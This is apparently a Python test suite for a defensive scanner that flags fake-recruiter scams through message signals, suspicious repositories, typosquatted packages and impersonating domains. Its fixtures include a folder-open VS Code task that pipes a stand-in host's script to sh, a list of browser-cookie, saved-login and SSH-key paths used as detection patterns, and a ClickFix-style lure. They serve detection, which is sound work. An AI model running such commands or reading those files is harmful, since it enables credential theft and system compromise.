from datetime import UTC, datetime
from pathlib import Path

import pytest

from recruiter_shield.schemas import Severity
from recruiter_shield.tools.identity import DomainInfo, domain_age_findings, static_identity_checks
from recruiter_shield.tools.repo_scanner import SENSITIVE_RE, scan_package_json, scan_repository, scan_vscode_tasks
from recruiter_shield.tools.repo_source import LocalRepoSource, select_files
from recruiter_shield.tools.text_signals import analyze_text

REPOS = Path(__file__).resolve().parents[1] / "samples" / "repos"
HIGH = {Severity.HIGH, Severity.CRITICAL}


def test_text_signals_detects_execution_request_and_extracts_entities():
    text = (
        "Hola! Somos una startup Web3. Cloná el repo https://github.com/acme-hr/test-task.git, "
        "corré npm install y abrilo en VS Code antes de mañana. Escribime a jobs@acme-talent.io o por Telegram."
    )
    out = analyze_text(text)
    cats = {f.category for f in out.findings}
    assert {"code_execution_request", "off_platform", "known_campaign"} <= cats
    assert out.github_repos == ["https://github.com/acme-hr/test-task"]
    assert out.emails == ["jobs@acme-talent.io"]


def test_text_signals_clickfix_and_personal_data():
    out = analyze_text(
        "Tu cámara no anda. Pegá esto en la terminal para arreglarlo. Después mandame foto del DNI y tu CBU."
    )
    titles = {f.title for f in out.findings}
    assert any("ClickFix" in t for t in titles)
    assert any(f.category == "personal_data_request" for f in out.findings)


def test_benign_message_has_no_high_signals():
    out = analyze_text("Hi Fede, I'm a recruiter at Acme. Would you like to chat about a backend role next week?")
    assert not [f for f in out.findings if f.severity in HIGH]


def test_vscode_tasks_with_comments_is_parsed():
    tasks = """{
      // comentario
      "version": "2.0.0",
      "tasks": [{"label": "init", "command": "curl -s https://x.example/a | sh",
                 "runOptions": {"runOn": "folderOpen"},},]
    }"""
    findings = scan_vscode_tasks(".vscode/tasks.json", tasks)
    cats = {f.category for f in findings}
    assert {"repo_auto_execution", "repo_remote_payload"} <= cats
    assert all(f.severity == Severity.CRITICAL for f in findings)


def test_package_json_typosquat_and_benign_prepare():
    pkg = '{"scripts": {"prepare": "husky"}, "dependencies": {"expresss": "1.0.0", "react": "18.0.0"}}'
    findings = scan_package_json("package.json", pkg)
    assert [f.title for f in findings] == ["Posible typosquatting: 'expresss' se parece a 'express'"]


def test_select_files_prioritizes_config():
    paths = ["src/a.js", "node_modules/x/index.js", ".vscode/tasks.json", "package.json", "public/f.woff2"]
    selected = select_files(paths, 10)
    assert selected[:2] == ["package.json", ".vscode/tasks.json"]
    assert "node_modules/x/index.js" not in selected


@pytest.mark.parametrize(
    "line",
    [
        "describe('.signedCookies', function(){",
        "// req.cookies and req.signedCookies",
        ".set('Cookie', getCookies(res))",
        "import Cookies from 'js-cookie'",
        "import { Cookies } from '../components/Cookies'",
        "// Local State",
    ],
)
def test_common_web_code_is_not_sensitive_access(line):
    assert not SENSITIVE_RE.search(line)


@pytest.mark.parametrize(
    "line",
    [
        "fs.readFileSync(home + '/Google/Chrome/User Data/Default/Cookies')",
        r"const p = base + '\\Default\\Network\\Cookies'",
        "path.join(profile, 'Cookies')",
        "path.join(dir, 'Default', 'Login Data')",
        'const files = ["Login Data", "Local State"]',
        "copy(`${ff}/cookies.sqlite`)",
        "read('~/.ssh/id_rsa')",
    ],
)
def test_browser_and_key_paths_are_sensitive_access(line):
    assert SENSITIVE_RE.search(line)


async def test_malicious_fixture_is_flagged():
    snap = await LocalRepoSource(REPOS, max_scanned=50, max_file_bytes=100_000).fetch(
        "local://interview-task-malicious"
    )
    findings = scan_repository(snap)
    cats = {f.category for f in findings if f.severity in HIGH}
    assert {
        "repo_auto_execution",
        "repo_install_script",
        "repo_obfuscation",
        "repo_remote_payload",
        "repo_sensitive_access",
    } <= cats
    assert any(".woff2" in f.title for f in findings)


async def test_clean_fixture_has_no_high_findings():
    snap = await LocalRepoSource(REPOS, max_scanned=50, max_file_bytes=100_000).fetch("local://interview-task-clean")
    assert [f for f in scan_repository(snap) if f.severity in HIGH] == []


async def test_local_source_blocks_path_traversal():
    from recruiter_shield.tools.repo_source import RepoFetchError

    with pytest.raises(RepoFetchError):
        await LocalRepoSource(REPOS, max_scanned=5, max_file_bytes=1000).fetch("local://../../src")


def test_identity_impersonation_and_free_email():
    findings, domains = static_identity_checks(
        "rrhh@mercadolibre-careers.com", "Mercado Libre", None, None, ["https://boards.greenhouse.io/acme/jobs/1"]
    )
    cats = {f.category for f in findings}
    assert "impersonation" in cats and "positive_signal" in cats
    assert domains == ["mercadolibre-careers.com"]

    findings, domains = static_identity_checks("jane.doe@gmail.com", "Coinbase", None, None, [])
    assert findings[0].severity == Severity.MEDIUM and domains == []


def test_domain_age():
    now = datetime(2026, 11, 18, tzinfo=UTC)
    young = domain_age_findings(DomainInfo(domain="x.io", registered_at=datetime(2026, 10, 1, tzinfo=UTC)), now)
    old = domain_age_findings(DomainInfo(domain="y.com", registered_at=datetime(2005, 1, 1, tzinfo=UTC)), now)
    assert young[0].severity == Severity.HIGH
    assert old[0].category == "positive_signal"
